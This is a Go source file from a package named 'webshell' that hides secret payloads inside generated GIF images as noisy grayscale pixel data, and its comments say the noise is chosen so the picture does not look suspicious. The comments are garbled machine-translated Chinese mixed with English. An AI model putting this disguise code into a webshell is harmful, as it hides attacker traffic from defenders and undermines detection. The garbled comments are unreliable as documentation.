package webshell

// disguise_gif.go — GIF LZW allowdevicechain。
//
// secrettextwhendo光栅data，through GIF changebody LZW（8 bitcharacterfacevolume、9→12 bit递increasecodewide、LSB bithitpackage）
// compressenterimage像chunk。secrettextofafteruserandommachine像素repairfull w×h，保proofeachrowcomplete、solvecodedevicenotreport「image像datanotsufficient」，
// thereforepayloadareacarry 4 bytelengthfrontsuffixcomeconfirmrealboundary。
//
// LZW editsolvecodedirectuse compress/lzw of LSB changebody —— image/gif insidedepartmentuseofthenisit。
// handwritebitflowincodewide递increaseofboundaryabove极易andsolvecodedevicewrongbit（realtestsessionreadtononwaycode，such as 850），
// thisherenotrepeatbuildthiscountroundsub。
//
// 光栅searchintroduceisrandommachinevalue，whole张image呈噪point，熵andrealphotoclose to，not像pure色imagethatsampleone眼can疑。

import (
	"bytes"
	"compress/lzw"
	"crypto/rand"
	"encoding/binary"
	"errors"
	"fmt"
	"io"
)

const (
	gifMinCodeSize = 8
	// gifMaxDecode solvecompresslimit，防止constructbuildofallowdeviceinserviceend撑爆insideexist。
	gifMaxDecode = maxDisguiseRaw
)

type gifDisguise struct{}

func (gifDisguise) Name() string        { return "gif" }
func (gifDisguise) ContentType() string { return "image/gif" }

func (gifDisguise) Wrap(secret []byte) ([]byte, error) {
	if len(secret) == 0 {
		return nil, errors.New("gif: payloadisempty")
	}
	payload := packSecret(secret)

	// 画clothbypayload铺open，mostsmall 256×64，avoidappear 1 像素wideof怪image
	w := 256
	h := (len(payload) + w - 1) / w
	if h < 64 {
		h = 64
	}
	raw := make([]byte, w*h)
	copy(raw, payload)
	if len(payload) < len(raw) {
		if _, err := rand.Read(raw[len(payload):]); err != nil {
			return nil, fmt.Errorf("gif: generatefill像素failed: %w", err)
		}
	}

	var lz bytes.Buffer
	zw := lzw.NewWriter(&lz, lzw.LSB, gifMinCodeSize)
	if _, err := zw.Write(raw); err != nil {
		return nil, fmt.Errorf("gif: LZW encodingfailed: %w", err)
	}
	if err := zw.Close(); err != nil {
		return nil, fmt.Errorf("gif: LZW wrap upfailed: %w", err)
	}

	var buf bytes.Buffer
	buf.WriteString("GIF89a")
	writeLE16(&buf, uint16(w))
	writeLE16(&buf, uint16(h))
	buf.WriteByte(0xF7) // fullscope色table 256 色 + 8bit 色deep
	buf.WriteByte(0)    // 背景色searchintroduce
	buf.WriteByte(0)    // 像素widehighcompare
	// fullscope色table：灰rank渐change，allocatemergerandommachinesearchintroduce呈appear噪point
	for i := 0; i < 256; i++ {
		buf.Write([]byte{byte(i), byte(i), byte(i)})
	}
	buf.WriteByte(0x2C) // image像description符
	writeLE16(&buf, 0)
	writeLE16(&buf, 0)
	writeLE16(&buf, uint16(w))
	writeLE16(&buf, uint16(h))
	buf.WriteByte(0x00) // noscopedepartment色table、not隔row
	buf.WriteByte(gifMinCodeSize)
	buf.Write(gifSubBlocks(lz.Bytes()))
	buf.WriteByte(0x3B) // fileend
	return buf.Bytes(), nil
}

func (gifDisguise) Unwrap(container []byte) ([]byte, error) {
	if len(container) < 13 || !(string(container[:6]) == "GIF87a" || string(container[:6]) == "GIF89a") {
		return nil, errors.New("gif: notis GIF allowdevice")
	}
	w := int(binary.LittleEndian.Uint16(container[6:]))
	h := int(binary.LittleEndian.Uint16(container[8:]))
	if w <= 0 || h <= 0 || w*h > gifMaxDecode {
		return nil, errors.New("gif: 画cloth尺寸nonway")
	}
	packed := container[10]
	p := 13
	if packed&0x80 != 0 { // fullscope色table
		p += 3 << (uint(packed&0x07) + 1)
	}
	data, err := gifScanBlocks(container, p)
	if err != nil {
		return nil, err
	}
	zr := lzw.NewReader(bytes.NewReader(data), lzw.LSB, gifMinCodeSize)
	defer zr.Close()
	raw := make([]byte, w*h)
	if _, err := io.ReadFull(zr, raw); err != nil {
		return nil, fmt.Errorf("gif: LZW solvecodefailed: %w", err)
	}
	return unpackSecret(raw)
}

// gifSubBlocks by GIF rule范tobitflowcutbecome ≤255 byteofsubchunk，by 0x00 end。
func gifSubBlocks(data []byte) []byte {
	var out bytes.Buffer
	for len(data) > 0 {
		n := len(data)
		if n > 255 {
			n = 255
		}
		out.WriteByte(byte(n))
		out.Write(data[:n])
		data = data[n:]
	}
	out.WriteByte(0x00)
	return out.Bytes()
}

// gifScanBlocks skippassedimage像description符andoptionalofscopedepartment色table，spellconnectdatasubchunk。
func gifScanBlocks(b []byte, p int) ([]byte, error) {
	if p >= len(b) || b[p] != 0x2C {
		return nil, errors.New("gif: not foundimage像description符")
	}
	if p+10 > len(b) {
		return nil, errors.New("gif: image像description符notcomplete")
	}
	packed := b[p+9]
	q := p + 10
	if packed&0x80 != 0 { // scopedepartment色table
		q += 3 << (uint(packed&0x07) + 1)
	}
	if q+1 > len(b) {
		return nil, errors.New("gif: lack LZW mostsmallcodewide")
	}
	q++ // skippassedmostsmallcodewidebyte
	var out bytes.Buffer
	for q < len(b) {
		n := int(b[q])
		q++
		if n == 0 {
			return out.Bytes(), nil
		}
		if q+n > len(b) {
			return nil, errors.New("gif: datasubchunk越boundary")
		}
		out.Write(b[q : q+n])
		q += n
	}
	return nil, errors.New("gif: datasubchunklackendmark")
}

func writeLE16(w io.Writer, v uint16) {
	var b [2]byte
	binary.LittleEndian.PutUint16(b[:], v)
	_, _ = w.Write(b[:])
}
